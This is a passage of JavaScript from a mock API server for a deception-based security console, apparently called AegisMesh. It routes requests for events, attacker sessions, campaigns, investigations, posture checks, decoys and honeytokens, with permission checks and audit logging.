      if (byIds === (b.all === true)) return fail(res, 'invalid_argument', 'send either ids or all:true');
      if (byIds && (b.ids.length > 200 || b.ids.some((x) => typeof x !== 'string' || !/^ntf_[0-9a-f]{16}$/.test(x)))) return fail(res, 'invalid_argument', 'ids must be notification ids (at most 200)');
      if (b.before !== undefined && (typeof b.before !== 'string' || Number.isNaN(Date.parse(b.before)))) return fail(res, 'invalid_argument', 'before must be RFC 3339');
      const unread = N.markRead(me, perms, b);
      pushUnread(T, s.id, me, perms);
      return send(res, 200, { unread });
    }
    if (p === '/notifications/stream' && m === 'GET') {
      if (ROUND13 && tooMany(notifyStreams, 'notification')) return;
      if (notifyStreams.size >= 32) return fail(res, 'unavailable', 'too many streams');
      res.writeHead(200, securityHeaders({ 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-store', Connection: 'keep-alive' }));
      res.write(': connected\n\n');
      notifyStreams.set(res, { tenant: T.name, sid: s.id, who: me, perms, by: s.account_id });
      sse(res, 'unread', { unread: N.unreadCount(me, perms) });
      req.on('close', () => notifyStreams.delete(res));
      return;
    }
    if (p === '/me/notification-preferences') {
      if (m === 'GET') return send(res, 200, N.prefs(me));
      if (m === 'PUT') {
        let b;
        try { b = await readBody(req, ['kinds', 'min_severity']); } catch (err) { return fail(res, 'invalid_argument', err.message); }
        const out = N.putPrefs(me, b);
        if (out.error) return fail(res, 'invalid_argument', out.error);
        audit(who.name, who.role, 'preferences.update', 'notifications', 'ok', remote);
        pushUnread(T, s.id, me, perms);
        return send(res, 200, N.prefs(me));
      }
    }
    return fail(res, 'not_found', 'no such endpoint');
  }

  // ---- Round 5: accounts, access and settings (mock-accounts.mjs) ----------
  if (ROUND5 && await accounts.handle({
    req, res, url, p, m, s, sessions, send, fail, readBody, audit, who, remote, endStreams, T,
    headers: securityHeaders,
    flags: { failPrefs: FAIL_PREFS, oidc: OIDC_AUTH, tokenAuth: TOKEN_AUTH, fleetHub: FLEET_MODE === 'hub' || FLEET_MODE === 'both', acceptEvidence: localTenant.fleet.accepting },
    acceptedCount: () => acceptance.count(),
  })) return;

  if (p === '/session') {
    if (m === 'GET') return send(res, 200, sessionView(s));
    if (m === 'DELETE') {
      sessions.delete(s.id);
      endStreams(s.id);
      audit(who.name, who.role, 'session.logout', '', 'ok', remote);
      return send(res, 204, null, { 'Set-Cookie': 'aegismesh_session=; HttpOnly; SameSite=Strict; Path=/; Max-Age=0' });
    }
  }

  // Move this session to another member tenant: a new session id and CSRF
  // token, the original expiry, the old session and its streams ended. The
  // departing chain records the switch without naming the target.
  if (p === '/session/tenant' && m === 'POST') {
    let b;
    try { b = await readBody(req, ['tenant']); } catch (err) { return fail(res, 'invalid_argument', err.message); }
    if (typeof b.tenant !== 'string' || !b.tenant) return fail(res, 'invalid_argument', 'tenant is required');
    if (!s.tenants.includes(b.tenant) || !tenants.has(b.tenant)) return fail(res, 'not_found', 'tenant not found');
    audit(who.name, who.role, 'session.tenant_switch', '', 'ok', remote);
    sessions.delete(s.id);
    endStreams(s.id);
    const { id: _old, ...rest } = s;
    const sid = randomBytes(24).toString('base64url');
    const next = { ...rest, tenant: b.tenant, csrf_token: randomBytes(24).toString('base64url') };
    sessions.set(sid, next);
    return send(res, 200, sessionView(next), { 'Set-Cookie': sessionCookie(sid) });
  }

  if (ROUND6 && m === 'GET' && p === '/permissions') return send(res, 200, accounts.permissions);

  // The baseline permission of every other route (writes add their own
  // check below): analysis views, investigations and the fleet have their
  // own read permission; everything else reads evidence.
  {
    const base = /^\/(posture|digest|coverage|recommendations)(\/|$)/.test(p) && m === 'GET' ? 'analysis.read'
      : /^\/posture\/[^/]+\/accept$/.test(p) ? 'settings.manage'
        : p.startsWith('/investigations') && m === 'GET' && !/\/report$/.test(p) ? 'investigations.read'
          : p.startsWith('/investigations') ? null
            : p === '/fleet' || p.startsWith('/fleet/') ? (m === 'GET' && !p.startsWith('/fleet/enrollment-tokens') ? 'fleet.read' : null)
              : p.startsWith('/audit') || p.startsWith('/export/') || /\/report$/.test(p) ? null
                : 'evidence.read';
    if (base && !need(base, p.replace(/^\//, '').replace(/\//g, '.'))) return;
  }

  if (m === 'GET' && p === '/overview') {
    const w = windowParam(url, res);
    return w && send(res, 200, overview(T, w));
  }

  if (m === 'GET' && p === '/events') {
    for (const k of url.searchParams.keys()) if (![...EVENT_FILTER_KEYS, 'cursor', 'limit'].includes(k)) return fail(res, 'invalid_argument', `unknown parameter "${k}"`);
    const q = Object.fromEntries(url.searchParams);
    const { filters, rejected } = normalizeEventFilters(q);
    if (rejected.length) return fail(res, 'invalid_argument', `invalid ${rejected[0]}`);
    const matched = events.filter((e) => matchesEventFilters(e, filters));
    const pg = paginate(matched, url);
    if (pg.error) return fail(res, 'invalid_argument', pg.error);
    return send(res, 200, { events: pg.page.map(summaryOf), next_cursor: pg.next, total_matched: matched.length });
  }

  if (m === 'GET' && p === '/events/stream') {
    for (const k of url.searchParams.keys()) if (k !== 'node') return fail(res, 'invalid_argument', `unknown parameter "${k}"`);
    const nodeRaw = url.searchParams.get('node');
    const node = nodeRaw === null ? '' : normalizeNodeFilter(nodeRaw);
    if (nodeRaw !== null && !node) return fail(res, 'invalid_argument', 'node must be "local" or a 32-hex node id');
    if (ROUND13 && tooMany(streams, 'event')) return;
    if (streams.size >= 16) return fail(res, 'unavailable', 'too many streams');
    res.writeHead(200, securityHeaders({ 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-store', Connection: 'keep-alive' }));
    res.write(': connected\n\n');
    streams.set(res, { tenant: T.name, sid: s.id, node, by: s.account_id });
    req.on('close', () => streams.delete(res));
    if (AUTO_BURST) setTimeout(() => { if (streams.has(res)) burst(AUTO_BURST); }, 3000).unref();
    return;
  }

  let mm;
  if (m === 'GET' && (mm = /^\/events\/([0-9a-f]{32})$/.exec(p))) {
    for (const k of url.searchParams.keys()) if (k !== 'node') return fail(res, 'invalid_argument', `unknown parameter "${k}"`);
    const nodeRaw = url.searchParams.get('node');
    const node = nodeRaw === null ? '' : normalizeNodeFilter(nodeRaw);
    if (nodeRaw !== null && !node) return fail(res, 'invalid_argument', 'node must be "local" or a 32-hex node id');
    // Contract: an explicit origin wins; without one, local is preferred,
    // a unique remote match resolves, and several remote matches are 404.
    let e;
    if (node) e = T.byKey.get(keyOf(mm[1], node));
    else {
      e = T.localById(mm[1]);
      if (!e) {
        const remote = events.filter((x) => x.node && x.id === mm[1]);
        e = remote.length === 1 ? remote[0] : undefined;
      }
    }
    if (!e) return fail(res, 'not_found', 'event not in index');
    const origin = originOf(e);
    const related = (e._cites
      ? e._cites.map((id) => T.byKey.get(keyOf(id, origin))).filter(Boolean)
      : events.filter((x) => originOf(x) === origin && x._cites?.includes(e.id))).map(summaryOf);
    const findings = e.rule_ids.filter((r) => r.startsWith('CR-') === false).map((r) => {
      const rule = DETECTION_RULES.find((x) => x.id === r);
      return { rule_id: r, severity: rule?.severity || (ROUND13 && RULE_BY_ID.get(r)?.severity) || e.severity, confidence: pick(['low', 'medium', 'high']), reason: `${rule?.title || r} matched (static rule text).` };
    });
    const integrity = e._integrity ? { verified: true, algorithm: 'sha256', error: '' } : { verified: false, algorithm: 'sha256', error: 'payload hash mismatch' };
    if (e.node) Object.assign(integrity, { scope: 'hub_payload_hash_consistency', description: 'Verified on the hub against the envelope payload hash; consistency, not provenance.' });
    // The retained analysis session containing this event (origin-qualified),
    // or "" when it is outside the analysis snapshot.
    // Raw detail reads are sensitive reads: audited before the response.
    audit(who.name, who.role, 'event.read', `${origin}:${e.id}`, 'ok', remote);
    const session = sessionsOf(T.name, snapshot(events).events).find((x) => x._events.some((y) => y.id === e.id && originOf(y) === origin));
    return send(res, 200, {
      ...(e.node ? { node: e.node } : {}),
      summary: summaryOf(e), envelope: envelope(e), integrity, findings, related,
      session_id: session ? session.id : '',
      // Investigations annotate bare ids that resolve to local observations only.
      investigations: e.node ? [] : [...T.investigations.values()].filter((i) => i.event_ids.includes(e.id)).map((i) => ({ id: i.id, title: i.title, status: i.status, ...(ROUND11 ? { archived: Boolean(i.archived_at), kept: Boolean(i.kept[e.id]) } : {}) })),
      ...(ROUND11 ? { evidence_source: 'index' } : {}),
    });
  }

  if (m === 'GET' && p === '/sources' && !ROUND12 && ['seen', 'scope'].some((k) => url.searchParams.has(k))) return fail(res, 'invalid_argument', 'unknown query parameter');
  // Open cases of the addresses in an answer; null for a role that may not
  // read cases, which is not the same as none.
  const sourceOfEvent = (id) => T.localById(id)?.source || '';
  const casesFor = (sources) => (perms.includes('investigations.read') ? casesBy({ investigations: [...T.investigations.values()], sources, sourceOf: sourceOfEvent }) : null);
  const seenParam = url.searchParams.get('seen') || '';
  if (seenParam && !['first_time', 'before', 'unknown'].includes(seenParam)) return fail(res, 'invalid_argument', 'seen must be first_time, before or unknown');
  if (ROUND12 && m === 'GET' && p === '/sources' && url.searchParams.get('scope') === 'remembered') {
    const w = url.searchParams.get('window') || 'all';
    const sort = url.searchParams.get('sort') || 'last_seen';
    const limit = Number(url.searchParams.get('limit') || 50);
    if (!Object.hasOwn(REMEMBERED_WINDOWS, w)) return fail(res, 'invalid_argument', 'window must be 1h, 24h, 7d, 30d, 90d or all');
    if (!REMEMBERED_SORTS.includes(sort)) return fail(res, 'invalid_argument', `sort must be one of ${REMEMBERED_SORTS.join(', ')}`);
    if (!Number.isInteger(limit) || limit < 1 || limit > 200) return fail(res, 'invalid_argument', 'limit must be 1..200');
    let offset = 0;
    let asOf = new Date().toISOString();
    if (url.searchParams.get('cursor')) {
      try {
        const c = JSON.parse(Buffer.from(url.searchParams.get('cursor'), 'base64url').toString());
        if (c.s !== 'remembered' || c.w !== w || c.by !== sort || c.seen !== seenParam || !Number.isInteger(c.o) || c.o < 0) throw new Error('scope');
        offset = c.o;
        asOf = c.t;
      } catch { return fail(res, 'invalid_argument', 'invalid cursor'); }
    }
    const remembered = rememberedPage(memoryOf(T), { window: w, sort, seen: seenParam, limit, offset, asOf, indexed: (k) => events.filter((e) => e.source === k).length });
    return send(res, 200, { ...remembered, visitors: null, cases: casesFor(remembered.sources.map((x) => x.source)) });
  }

  if (m === 'GET' && p === '/sources') {
    const w = windowParam(url, res);
    if (!w) return;
    const limit = Number(url.searchParams.get('limit') || 50);
    if (!Number.isInteger(limit) || limit < 1 || limit > 200) return fail(res, 'invalid_argument', 'limit must be 1..200');
    if (!ROUND11) {
      if (['sort', 'cursor'].some((k) => url.searchParams.has(k))) return fail(res, 'invalid_argument', 'unknown parameter');
      return send(res, 200, { sources: sourceSummaries(events.filter((e) => Date.parse(e.time) > Date.now() - WINDOW_MS[w])).slice(0, limit) });
    }
    const sort = url.searchParams.get('sort') || 'events';
    if (!Object.hasOwn(SOURCE_SORTS, sort)) return fail(res, 'invalid_argument', 'sort must be events, severity, last_seen or canary_touches');
    let offset = 0;
    let asOf = new Date().toISOString();
    if (url.searchParams.get('cursor')) {
      try {
        const c = JSON.parse(Buffer.from(url.searchParams.get('cursor'), 'base64url').toString());
        if (c.s !== 'sources' || c.w !== w || c.by !== sort || (c.seen || '') !== seenParam || !Number.isInteger(c.o) || c.o < 0) throw new Error('scope');
        offset = c.o;
        asOf = c.t;
      } catch { return fail(res, 'invalid_argument', 'invalid cursor'); }
    }
    const until = Date.parse(asOf);
    const list = sourceSummaries(events.filter((e) => Date.parse(e.time) > until - WINDOW_MS[w] && Date.parse(e.time) <= until));
    const page = { sort, window: w, offset, limit, asOf, cover: coverOf(T, until - WINDOW_MS[w], until) };
    if (!ROUND12) return send(res, 200, sourcePage(list, page));
    const known = memoryOf(T);
    const since = until - WINDOW_MS[w];
    const kept = list.filter((x) => !seenParam || seenAt(known, x.source, since) === seenParam);
    const body = sourcePage(kept, { ...page, seen: seenParam });
    return send(res, 200, {
      ...body, cases: casesFor(body.sources.map((x) => x.source)), local: localOf(kept.map((x) => x.source)), visitors: visitorsOf(T, since, until), scope: 'indexed', figures_from: 'index', by_seen: splitSeen(known, list.map((x) => x.source), since), seen_reference: new Date(since).toISOString(), visitor_memory: known.status,
      sources: body.sources.map((x) => ({ ...x, seen: seenAt(known, x.source, since), indexed_events: events.filter((e) => e.source === x.source).length, memory: publicMemory(known.by.get(x.source)) })),
    });
  }

  if (m === 'GET' && (mm = /^\/sources\/([^/]+)$/.exec(p))) {
    let key;
    try { key = decodeURIComponent(mm[1]); } catch { return fail(res, 'invalid_argument', 'bad source encoding'); }
    const list = events.filter((e) => e.source === key);
    const known = ROUND12 ? memoryOf(T) : null;
    if (!list.length && known) {
      const kept = rememberedSource(known, key);
      if (kept) return send(res, 200, { ...kept, cases: casesFor([key]), inter_arrival: interArrival([]) });
    }
    if (!list.length && ROUND13) return send(res, 404, neverCame(key, known));
    if (!list.length) return fail(res, 'not_found', 'source not in index');
    const pg = paginate(list, url);
    if (pg.error) return fail(res, 'invalid_argument', pg.error);
    return send(res, 200, { source: sourceSummaries(list)[0], events: pg.page.map(summaryOf), next_cursor: pg.next, inter_arrival: interArrival(list),
      ...(known ? { cases: casesFor([key]), figures_from: 'index', indexed_events: list.length, latest_visit: visitorOf(known, key, known.by.get(key)?._visits[0].first_seen || list[0].time), memory: withVisits(known.by.get(key)), visitor_memory: known.status } : {}) });
  }

  if (m === 'GET' && p === '/sensors') {
    // Local sensors belong to the local tenant; others get an empty list.
    return send(res, 200, {
      sensors: !T.local ? [] : [...SENSORS, ...AI_SENSORS].map((x) => {
        const mine = T.localEvents().filter((e) => e.sensor.id === x.id);
        return { ...x, events_total: mine.length, last_event_at: mine[0]?.time || '', by_classification: Object.fromEntries(CLASSES.slice(0, 2).map((c) => [c, mine.filter((e) => e.classification === c).length])) };
      }),
    });
  }

  if (m === 'GET' && p === '/rules') {
    if (!T.local) return send(res, 200, { rules: [] });
    return send(res, 200, {
      rules: CATALOG_RULES.map((r) => ruleRecord({ frameworks: RULE_FRAMEWORKS[r.id] || [], id: r.id, family: r.family, title: r.title, severity: r.severity, enabled: r.id !== 'CR-CANARY-AFTER-SCAN' })),
    });
  }

  // ---- Derived views (ADR-0022) ---------------------------------------------
  const strictQuery = (allowed) => {
    const seen = new Set();
    for (const k of url.searchParams.keys()) {
      if (!allowed.includes(k) || seen.has(k)) { fail(res, 'invalid_argument', `unknown or duplicate parameter "${k}"`); return false; }
      seen.add(k);
    }
    return true;
  };
  const analysisWindow = () => {
    const w = url.searchParams.get('window') ?? '24h';
    if (!WINDOW_MS[w]) { fail(res, 'invalid_argument', 'window must be 1h, 24h or 7d'); return null; }
    return w;
  };
  const snap = () => snapshot(events, T.local ? 'complete' : 'unavailable');
  // Round 4: each session's campaign (when it shares a playbook with other
  // sources) and its actor profile. Campaigns are derived once per snapshot.
  const campaignIndex = new WeakMap();
  const campaignIdOf = (session, sn) => {
    let index = campaignIndex.get(sn);
    if (!index) {
      index = new Map();
      for (const c of campaignsOf(sessionsOf(T.name, sn.events))) for (const mem of c._members) index.set(mem.session.id, c.id);
      campaignIndex.set(sn, index);
    }
    return index.get(session.id) ?? null;
  };
  const definedBy = new WeakMap();
  const definingOf = (sn) => {
    if (!definedBy.has(sn)) definedBy.set(sn, campaignsOf(sessionsOf(T.name, sn.events)));
    return definedBy.get(sn);
  };
  const insightOf = (session, sn) => {
    const own = campaignIdOf(session, sn);
    return ROUND13
      ? { campaign_id: own, actor: mixedActor(actorOf(session), session), client_changes: clientChanges(session), contained_campaigns: containedIn(session, definingOf(sn), own) }
      : { campaign_id: own, actor: actorOf(session) };
  };
  const withInsight = (session, sn) => ({ ...publicSession(session), ...(ROUND4 ? insightOf(session, sn) : {}) });
  const SESSION_ID = /^[0-9a-f]{32}$/;
  const findSession = (id) => {
    if (!SESSION_ID.test(id)) { fail(res, 'invalid_argument', 'malformed session id'); return null; }
    const sn = snap();
    const hit = sessionsOf(T.name, sn.events).find((x) => x.id === id);
    if (!hit) { fail(res, 'not_found', 'session is no longer indexed'); return null; }
    return { session: hit, sn };
  };
  const attachment = (body, type, name, sn, extra = {}) => {
    res.writeHead(200, securityHeaders({
      'Content-Type': type, 'Content-Disposition': `attachment; filename="${name}"`, 'Cache-Control': 'no-store',
      'X-AegisMesh-Index-History': sn.bounds.index.history, 'X-AegisMesh-Index-Events': String(sn.bounds.index.events),
      'X-AegisMesh-Scanned-Events': String(sn.bounds.scanned_events), 'X-AegisMesh-Scan-Limit': String(sn.bounds.scan_limit),
      'X-AegisMesh-Scan-Truncated': String(sn.bounds.scan_truncated), ...extra,
    }));
    res.end(body);
  };

  // The one grouping /visit-groups and /digest share.
  const groupsOf = (w, withhold = false) => {
    const sn = snap();
    const now = Date.now();
    const list = sessionsOf(T.name, sn.events).filter((x) => Date.parse(x.last_seen) >= now - WINDOW_MS[w]).map((x) => withInsight(x, sn));
    const known = ROUND12 ? memoryOf(T) : null;
    const seen = known ? { split: (sources) => splitSeen(known, sources, now - WINDOW_MS[w]), of: (source) => seenAt(known, source, now - WINDOW_MS[w]) } : null;
    const body = { ...visitGroups({ window: w, asOf: new Date(now).toISOString(), sessions: list, rules: CATALOG_RULES, cover: coverOf(T, now - WINDOW_MS[w], now, sn), bounds: sn.bounds, withhold, seen }), ...(known ? { visitor_memory: known.status } : {}) };
    if (!known) return body;
    const since = now - WINDOW_MS[w];
    const out = trustedGroups(body, { memory: known, sessions: list, since, until: now, partial: body.window_coverage.status === 'partial', list: sourceSummaries(events.filter((e) => Date.parse(e.time) > since)) });
    return { ...out, cases: withhold ? null : casesFor(out.groups.flatMap((g) => g.examples.map((x) => x.source))) };
  };
  if (ROUND11 && m === 'GET' && p === '/visit-groups') {
    if (!strictQuery(['window'])) return;
    const w = analysisWindow();
    return w && send(res, 200, groupsOf(w));
  }

  if (m === 'GET' && p === '/sessions') {
    const FILTERS = ['severity', 'reading', 'rule', 'group', ...(ROUND12 ? ['seen'] : [])];
    if (!strictQuery(['window', 'source', 'limit', 'cursor', ...(ROUND11 ? FILTERS : [])])) return;
    const picked = Object.fromEntries(FILTERS.map((k) => [k, url.searchParams.get(k) || '']));
    const scope = JSON.stringify(picked);
    const matches = sessionFilter(picked, CATALOG_RULES);
    if (typeof matches === 'string') return fail(res, 'invalid_argument', `invalid ${matches}`);
    const w = analysisWindow();
    if (!w) return;
    const source = url.searchParams.get('source') ?? '';
    if (Buffer.byteLength(source) > 255) return fail(res, 'invalid_argument', 'source too long');
    const limit = Number(url.searchParams.get('limit') || 50);
    if (!Number.isInteger(limit) || limit < 1 || limit > 200) return fail(res, 'invalid_argument', 'limit must be within 1..200');
    let offset = 0;
    let asOf = new Date().toISOString();
    const raw = url.searchParams.get('cursor');
    if (raw) {
      try {
        const c = JSON.parse(Buffer.from(raw, 'base64url').toString());
        if (c.s !== 'attacker_sessions' || c.w !== w || c.src !== source || c.f !== scope || !Number.isInteger(c.o) || c.o < 0) throw new Error('scope');
        offset = c.o;
        asOf = c.t;
      } catch { return fail(res, 'invalid_argument', 'invalid cursor'); }
    }
    const sn = snap();
    const end = Date.parse(asOf);
    const all = sessionsOf(T.name, sn.events).filter((x) => Date.parse(x.last_seen) >= end - WINDOW_MS[w] && Date.parse(x.first_seen) <= end && (!source || x.source === source)).map((x) => withInsight(x, sn)).filter(matches)
      .map((x) => (ROUND12 ? { ...x, visitor: visitorOf(memoryOf(T), x.source, x.first_seen) } : x)).filter((x) => !seenParam || x.visitor.seen === seenParam);
    const page = all.slice(offset, offset + limit);
    const next = offset + limit < all.length ? Buffer.from(JSON.stringify({ s: 'attacker_sessions', w, src: source, f: scope, o: offset + limit, t: asOf })).toString('base64url') : '';
    return send(res, 200, { sessions: page, total_matched: all.length, next_cursor: next, as_of: asOf, window: w, bounds: sn.bounds, ...(ROUND11 ? { window_coverage: coverOf(T, end - WINDOW_MS[w], end, sn) } : {}), ...(ROUND12 ? { visitor_memory: memoryOf(T).status, cases: casesFor(page.map((x) => x.source)) } : {}) });
  }

  const reportMatch = p.match(/^\/sessions\/([^/]+)\/report$/);
  if (m === 'GET' && reportMatch) {
    if (!strictQuery([])) return;
    if (!need('reports.download', 'session.report', decodeURIComponent(reportMatch[1]))) return;
    const found = findSession(decodeURIComponent(reportMatch[1]));
    if (!found) return;
    audit(who.name, who.role, 'session.report', found.session.id, 'ok', remote);
    const body = renderReport({ scope: `Session ${found.session.id} (source key shown below; not an actor identity)`, title: found.session.source, events: found.session._events, sessions: [found.session] });
    return attachment(body, 'text/markdown; charset=utf-8', 'aegismesh-observation-report.md', found.sn);
  }

  // The source's other visits, and the open cases that hold events of this one.
  const relatedTo = (x, sn) => {
    const others = sessionsOf(T.name, sn.events).filter((y) => y.source === x.source && y.id !== x.id).map((y) => visitSummary(withInsight(y, sn)));
    const ids = new Set(x._events.filter((e) => !e.node).map((e) => e.id));
    return {
      other_visits: { count: others.length, max_severity: others.reduce((b, y) => (SEV.indexOf(y.max_severity) > SEV.indexOf(b) ? y.max_severity : b), ''), latest: others[0] || null, visits: others.slice(0, 10) },
      cases: perms.includes('investigations.read') ? [...T.investigations.values()].filter((i) => i.status !== 'closed' && !i.archived_at).map((i) => ({ id: i.id, title: i.title, status: i.status, events: i.event_ids.filter((id) => ids.has(id)).length })).filter((i) => i.events) : null,
    };
  };
  const sessionMatch = p.match(/^\/sessions\/([^/]+)$/);
  if (m === 'GET' && sessionMatch) {
    if (!strictQuery([])) return;
    const found = findSession(decodeURIComponent(sessionMatch[1]));
    return found && send(res, 200, { ...(ROUND12 ? trustedVisit(sessionDetail(found.session), { ...found.session, actor: actorOf(found.session) }) : sessionDetail(found.session)), ...(ROUND4 ? insightOf(found.session, found.sn) : {}), ...(ROUND13 ? { ...partsOf(found.session), ...(namedClients(found.session).length ? { client_families: namedClients(found.session) } : {}) } : {}), bounds: found.sn.bounds, ...(ROUND11 ? relatedTo(found.session, found.sn) : {}),
      ...(ROUND12 ? { visitor: visitorOf(memoryOf(T), found.session.source, found.session.first_seen), memory: withVisits(memoryOf(T).by.get(found.session.source)), visitor_memory: memoryOf(T).status } : {}) });
  }

  // ---- Round 4: campaigns, actor profiles, posture -------------------------------
  if (ROUND4 && m === 'GET' && p === '/campaigns') {
    if (!strictQuery([])) return;
    const sn = snap();
    const sessionsAll = sessionsOf(T.name, sn.events);
    const list = campaignsOf(sessionsAll);
    const known = ROUND12 ? memoryOf(T) : null;
    const gone = known ? known.campaigns.filter((c) => !list.some((x) => x.id === c.id)) : [];
    return send(res, 200, {
      items: list.map((c) => ({ ...publicCampaign(c), ...(known ? { memory: publicMemory(campaignMemory(known, c.id)), before_sample: false } : {}) })), scanned_sessions: sessionsAll.length, truncated: sn.bounds.scan_truncated, generated_at: new Date().toISOString(),
      ...(known ? { total_campaigns: list.length, remembered: gone.map(publicMemory), total_remembered: gone.length, visitor_memory: known.status } : {}),
    });
  }
  const campaignMatch = p.match(/^\/campaigns\/([^/]+)$/);
  if (ROUND4 && m === 'GET' && campaignMatch) {
    if (!strictQuery([])) return;
    const id = decodeURIComponent(campaignMatch[1]);
    if (!/^cmp_[0-9a-f]{12}$/.test(id)) return fail(res, 'invalid_argument', 'malformed campaign id');
    const sn = snap();
    const hit = campaignsOf(sessionsOf(T.name, sn.events)).find((c) => c.id === id);
    const known = ROUND12 ? memoryOf(T) : null;
    if (!hit && known && campaignMemory(known, id)) return send(res, 200, rememberedCampaign(known, id));
    if (!hit) return fail(res, 'not_found', 'campaign is no longer derivable from the index');
    const detail = (ROUND12 ? trustedCampaign : (x) => x)(campaignDetail(hit, (x) => withInsight(x, sn)));
    if (known) {
      const c = campaignMemory(known, id);
      Object.assign(detail, { figures_from: 'sample', memory: publicMemory(c), before_sample: false, remembered_visits: c ? rememberedVisits(c) : [], visitor_memory: known.status });
    }
    if (ROUND8) detail.event_ids_sample = memberEvents(hit._members.map((mem) => mem.session._events), 50).map((e) => e.id);
    return send(res, 200, detail);
  }
  // Round 8: open an investigation from a campaign or a session, with its
  // member events attached (bounded; newest per session first) and a first
  // note stating the basis and the caveat.
  const fromMatch = p.match(/^\/(campaigns|sessions)\/([^/]+)\/investigation$/);
  if (ROUND8 && m === 'POST' && fromMatch) {
    if (!need('investigations.write', 'investigation.create')) return;
    let b;
    try { b = await readBody(req, ['title', 'priority', 'max_events']); } catch (err) { return fail(res, 'invalid_argument', err.message); }
    if (b.title !== undefined && (typeof b.title !== 'string' || !b.title.trim() || b.title.length > 200)) return fail(res, 'invalid_argument', 'title must be 1..200 characters');
    if (b.priority !== undefined && !['low', 'medium', 'high'].includes(b.priority)) return fail(res, 'invalid_argument', 'bad priority');
    if (b.max_events !== undefined && (!Number.isInteger(b.max_events) || b.max_events < 1 || b.max_events > MAX_EVIDENCE)) return fail(res, 'invalid_argument', `max_events must be 1..${MAX_EVIDENCE}`);
    const id = decodeURIComponent(fromMatch[2]);
    const sn = snap();
    let lists;
    let d;
    let kind;
    if (fromMatch[1] === 'campaigns') {
      if (!/^cmp_[0-9a-f]{12}$/.test(id)) return fail(res, 'invalid_argument', 'malformed campaign id');
      const hit = campaignsOf(sessionsOf(T.name, sn.events)).find((c) => c.id === id);
      if (!hit) return fail(res, 'not_found', 'campaign is no longer derivable from the index');
      lists = hit._members.map((mem) => mem.session._events);
      d = publicCampaign(hit);
      kind = 'campaign';
    } else {
      const found = findSession(id);
      if (!found) return;
      lists = [found.session._events];
      d = publicSession(found.session);
      kind = 'session';
    }
    const attach = memberEvents(lists, b.max_events || MAX_EVIDENCE);
    const title = b.title?.trim() || (kind === 'campaign' ? `Campaign: ${d.label || d.id}` : `Session from ${d.source}${ROUND13 ? `: ${countText(lists.flat())}` : ''}`);
    const inv = newInv(T, title, b.priority || 'medium', attach.map((e) => e.id), who.name, 'open', { byId: s.account_id, origin: { kind, id: d.id } });
    for (const e of attach) inv.kept[e.id] = { at: inv.created_at };
    pushActivity(inv, { at: inv.created_at, actorId: s.account_id, actorName: who.name, kind: 'attach', detail: ROUND13 ? `attached ${attach.length} events from ${kind} ${d.id}` : `${attach.length} events from the ${kind}` });
    inv.notes.push({ id: hex(8), time: inv.created_at, author: who.name, text: ROUND13 ? openedNote(kind, d, lists.flat(), attach) : originNote(kind, d, attach.length) });
    pushActivity(inv, { at: inv.created_at, actorId: s.account_id, actorName: who.name, kind: 'note', detail: '' });
    audit(who.name, who.role, 'investigation.create', inv.id, 'ok', remote, ROUND12 ? `origin=${kind}:${d.id} events=${attach.length}` : `from ${kind} ${d.id}`);
    return send(res, 201, invView(T, inv, true));
  }
  if (ROUND4 && m === 'GET' && p === '/posture') {
    if (!strictQuery([])) return;
    const sensorsList = T.local ? [...SENSORS, ...AI_SENSORS] : [];
    const tokens = T.local ? tokenCatalog(decoyCatalog(sensorsList)) : [];
    return send(res, 200, postureBody(T, events, { caller: { canManage: perms.includes('settings.manage') && T.local, editing: accounts.overlay.editing } }));
  }
  const acceptMatch = p.match(/^\/posture\/([^/]+)\/accept$/);
  if (ROUND6 && acceptMatch && (m === 'POST' || m === 'DELETE')) {
    if (!T.local) { audit(who.name, who.role, 'authz.denied', '', 'denied', remote, 'posture.accept'); return fail(res, 'forbidden', 'requires settings.manage in the local tenant'); }
    let id;
    try { id = decodeURIComponent(acceptMatch[1]); } catch { id = ''; }
    const raw = postureBody(T, events, { raw: true });
    const check = raw.checks.find((c) => c.id === id);
    if (!check) return fail(res, 'not_found', 'no such posture check');
    if (!accounts.overlay.editing) return send(res, 409, { error: { code: 'editing_disabled', message: 'console settings editing is off (console.settings_editing: off)' } });
    if (m === 'POST') {
      let b;
      try { b = await readBody(req, ['reason', 'until']); } catch (err) { return fail(res, 'invalid_argument', err.message); }
      if (check.status !== 'attention') return send(res, 409, { error: { code: 'conflict', message: 'only checks that need attention can be accepted' } });
      const v = acceptance.validate(b);
      if (v.error) return fail(res, 'invalid_argument', v.error);
      acceptance.accept(id, s.account_id || who.name, v, who.name);
      accounts.overlay.record({ key: 'posture.accepted', from: `${id}: not accepted`, to: `${id}: accepted until ${v.until}`, reason: v.reason, action: 'update', actor_id: s.account_id || '', actor_name: who.name });
      audit(who.name, who.role, 'posture.accept', id, 'ok', remote, `until=${v.until} reason=${JSON.stringify(v.reason)}`);
    } else {
      if (acceptance.revoke(id)) accounts.overlay.record({ key: 'posture.accepted', from: `${id}: accepted`, to: `${id}: not accepted`, reason: 'Acceptance revoked.', action: 'revert', actor_id: s.account_id || '', actor_name: who.name });
      audit(who.name, who.role, 'posture.unaccept', id, 'ok', remote);
    }
    return send(res, 200, postureBody(T, events, { caller: { canManage: true, editing: accounts.overlay.editing } }).checks.find((c) => c.id === id));
  }

  if (m === 'GET' && p === '/coverage') {
    if (!strictQuery(['window'])) return;
    const w = analysisWindow();
    if (!w) return;
    const sn = snap();
    const until = Date.now();
    const since = until - WINDOW_MS[w];
    return send(res, 200, { frameworks: coverageOf(sn.events, since, until), bounds: sn.bounds, since: new Date(since).toISOString(), until: new Date(until).toISOString(), interpretation: INTERPRETATION });
  }

  // ---- Round 3: catalogs, digest, local SIEM event formats ------------------
  const catalogWindow = (allowed) => {
    if (!strictQuery(['window'])) return null;
    const w = url.searchParams.get('window') ?? '24h';
    if (!allowed.includes(w)) { fail(res, 'invalid_argument', `window must be ${allowed.join(', ')}`); return null; }
    return w;
  };
  // Local configuration belongs to the local tenant; others get empty lists.
  const localSensors = () => (T.local ? [...SENSORS, ...AI_SENSORS] : []);

  if (m === 'GET' && p === '/decoys') {
    const w = catalogWindow(CATALOG_WINDOWS);
    if (!w) return;
    const sn = snap();
    return send(res, 200, { decoys: decoysView(decoyCatalog(localSensors()), sn.events, w), bounds: sn.bounds });
  }

  if (m === 'GET' && p === '/honeytokens') {
    const w = catalogWindow(CATALOG_WINDOWS);
    if (!w) return;
    const sn = snap();
    const tokens = T.local ? tokenCatalog(decoyCatalog(localSensors())) : [];
